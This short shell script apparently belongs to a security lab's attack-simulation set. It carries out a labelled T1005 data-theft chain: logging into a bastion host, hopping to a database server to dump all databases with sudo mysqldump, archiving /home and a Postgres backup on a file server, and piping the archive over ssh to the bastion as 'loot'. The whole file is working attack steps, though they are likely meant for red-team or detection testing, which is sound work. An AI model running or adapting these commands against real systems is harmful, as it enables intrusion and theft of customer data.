#!/bin/sh
# Data theft (T1005): reach the database and file servers through the bastion, dump the customer
# data, stage it in one archive, then pull it back out to the attacker's foothold.
STEP_TOTAL=5; . /lab/attacks/lib.sh
use_ip
step "Logging in to the bastion jump host"
break_in bastion "id; hostname"
step "Reaching db01 across the internal network"
hop db01 "hostname; id; sudo -n -l"
step "Dumping the customer database on db01"
hop db01 "sudo /usr/local/bin/mysqldump --all-databases > /tmp/all.sql; ls -la /tmp/all.sql; echo dumped"
step "Collecting files from the file server (files01)"
hop files01 "tar czf /tmp/share.tgz /home 2>/dev/null; sudo /usr/local/bin/pg_dump backups > /tmp/b.sql 2>/dev/null; ls -la /tmp/share.tgz; echo collected"
step "Staging everything on the bastion for pickup"
hop files01 "cat /tmp/share.tgz | ssh $SSHOPT $CREDS_USER@bastion 'cat > /tmp/loot.tgz' 2>/dev/null; echo staged"
say "database dumped on db01, files collected on files01 and staged on the bastion"
done_attack "data theft finished"
